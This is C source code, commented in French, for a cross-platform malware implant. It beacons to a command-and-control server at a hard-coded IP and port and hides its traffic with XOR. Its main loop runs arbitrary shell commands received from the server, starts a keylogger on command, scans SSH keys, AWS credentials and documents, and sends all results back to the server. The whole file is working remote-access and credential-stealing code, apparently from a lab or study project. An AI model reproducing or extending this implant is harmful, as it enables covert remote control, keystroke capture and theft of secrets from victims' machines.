#include <stdio.h>
#include <string.h>
#include "../../common/include/xor.h" // clé et fonction XOR partagées
#ifdef _WIN32
    #include <winsock2.h>  // réseau Windows (remplace sys/socket.h)
    #include <windows.h>   // API Windows (CreateThread, Sleep, GetCurrentProcessId...)
#else
    #include <sys/socket.h>  // réseau Linux/macOS
    #include <netinet/in.h>  // sockaddr_in
    #include <arpa/inet.h>   // inet_addr, htons
    #include <unistd.h>      // close, sleep, getpid
#endif
#include <stdlib.h>
#include "../include/keylog.h"   // start_keylog, keylog_buffer
#include "../include/credscan.h" // scan_credentials
#ifndef _WIN32
    #include <pthread.h> // threads sur Linux/macOS
#endif

#ifndef _WIN32
// wrapper pour pthread_create : pthread attend void *(*)(void *) mais start_keylog prend un int
static void *keylog_thread(void *arg) { return start_keylog(*(int *)arg); }
#endif

int main()
{
    char agent_id[32];
    #ifdef _WIN32
        // sur Windows, getpid() n'existe pas — on utilise GetCurrentProcessId()
        snprintf(agent_id, sizeof(agent_id), "agent-%d", (int)GetCurrentProcessId());
    #else
        // sur Linux/macOS, getpid() retourne l'id du processus courant
        snprintf(agent_id, sizeof(agent_id), "agent-%d", getpid());
    #endif

    #ifdef _WIN32
        // initialisation obligatoire de Winsock avant tout appel réseau sur Windows
        WSADATA wsa;
        WSAStartup(MAKEWORD(2, 2), &wsa);
    #endif

    // création du socket TCP
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock == -1) { perror("socket"); return 1; }

    // configuration de l'adresse du serveur C2
    struct sockaddr_in server;
    server.sin_family = AF_INET;                          // protocole IPv4
    server.sin_addr.s_addr = inet_addr("192.168.64.1");   // IP du serveur C2
    server.sin_port = htons(4444);                        // port du serveur C2

    // connexion au serveur C2
    if (connect(sock, (struct sockaddr*)&server, sizeof(server)) == -1) {
        perror("connect");
        #ifdef _WIN32
            closesocket(sock); // fermeture socket Windows
        #else
            close(sock);       // fermeture socket Linux/macOS
        #endif
        return 1;
    }

    printf("[+] Connecté en tant que %s\n", agent_id);

    char buf[2048] = {0};     // buffer pour recevoir les commandes du serveur
    char output[65536] = {0}; // buffer pour stocker le résultat de la commande
    char line[1024] = {0};    // buffer temporaire pour lire ligne par ligne

    // boucle principale : beacon → reçoit commande → exécute → envoie résultat
    while (1) {
        // envoie un beacon au serveur pour signaler que l'implant est actif
        memset(buf, 0, sizeof(buf));
        snprintf(buf, sizeof(buf), "BEACON %s", agent_id);
        // chiffre le beacon avec XOR avant envoi
        uint8_t enc_buf[2048] = {0};
        xor_transform((uint8_t *)buf, enc_buf, strlen(buf), (uint8_t *)XOR_KEY, XOR_KEY_LEN);
        if (send(sock, enc_buf, strlen(buf), 0) == -1) break; // connexion perdue

        // attend la réponse du serveur (commande ou NONE)
        memset(buf, 0, sizeof(buf));
        int n = recv(sock, buf, sizeof(buf) - 1, 0);
        if (n <= 0) break; // connexion perdue
        // déchiffre la réponse du serveur avec XOR
        uint8_t dec_buf[2048] = {0};
        xor_transform((uint8_t *)buf, dec_buf, n, (uint8_t *)XOR_KEY, XOR_KEY_LEN);
        memcpy(buf, dec_buf, n);
        buf[n] = '\0';

        // si le serveur répond NONE, aucune commande en attente — on attend 5 secondes
        if (strcmp(buf, "NONE") == 0) {
            #ifdef _WIN32
                Sleep(5000); // pause 5 secondes sur Windows (en millisecondes)
            #else
                sleep(5);    // pause 5 secondes sur Linux/macOS
            #endif
            continue;
        }

        memset(output, 0, sizeof(output));

        if (strncmp(buf, "KEYLOG", 6) == 0) {
            // lancer le keylog dans un thread séparé :
            // sans ça, sur Windows SetWindowsHookEx ne reçoit jamais les touches
            // car la boucle de messages Windows a besoin de tourner dans son propre thread
            #ifdef _WIN32
                // CreateThread lance start_keylog en parallèle
                // (LPVOID)10 passe la durée (10 secondes) comme argument
                HANDLE t = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)start_keylog, (LPVOID)10, 0, NULL);
                if (t) {
                    WaitForSingleObject(t, 15000); // attend max 15 secondes que le thread finisse
                    CloseHandle(t);                // libère le handle du thread
                }
            #else
                pthread_t t;
                int duration = 10; // durée de capture en secondes
                pthread_create(&t, NULL, keylog_thread, &duration); // lance le thread
                pthread_join(t, NULL); // attend que le thread finisse avant de continuer
            #endif
            // récupère les touches capturées depuis le buffer global de keylog.c
            snprintf(output, sizeof(output), "%s", keylog_buffer[0] ? keylog_buffer : "[keylog failed]");

        } else if (strncmp(buf, "CREDSCAN", 8) == 0) {
            // scan des fichiers sensibles (~/.ssh, ~/.aws, ~/Documents, ~/Desktop)
            char *creds = scan_credentials();
            snprintf(output, sizeof(output), "%s", creds ? creds : "[credscan failed]");

        } else {
            // commande shell arbitraire : on l'exécute et on lit la sortie ligne par ligne
            FILE *fp = popen(buf, "r");
            if (fp == NULL) {
                snprintf(output, sizeof(output), "[!] Erreur execution\n");
            } else {
                size_t total = 0;
                while (fgets(line, sizeof(line), fp) != NULL) {
                    size_t len = strlen(line);
                    if (total + len < sizeof(output) - 1) {
                        strcat(output, line);
                        total += len;
                    }
                }
                pclose(fp);
            }
        }

        // envoie le résultat au serveur sous la forme "RESULT <agent_id> <output>"
        char result_msg[65536 + 128] = {0};
        snprintf(result_msg, sizeof(result_msg), "RESULT %s %s", agent_id, output);
        // chiffre le résultat avec XOR avant envoi
        size_t result_len = strlen(result_msg);
        uint8_t enc_result[65536 + 128] = {0};
        xor_transform((uint8_t *)result_msg, enc_result, result_len, (uint8_t *)XOR_KEY, XOR_KEY_LEN);
        send(sock, enc_result, result_len, 0);

        // pause avant le prochain beacon
        #ifdef _WIN32
            Sleep(5000); // pause 5 secondes sur Windows (en millisecondes)
        #else
            sleep(5);    // pause 5 secondes sur Linux/macOS
        #endif
    }

    // fermeture propre du socket
    #ifdef _WIN32
        closesocket(sock); // fermeture socket Windows
        WSACleanup();      // nettoyage Winsock — libère les ressources réseau Windows
    #else
        close(sock);       // fermeture socket Linux/macOS
    #endif
    return 0;
}
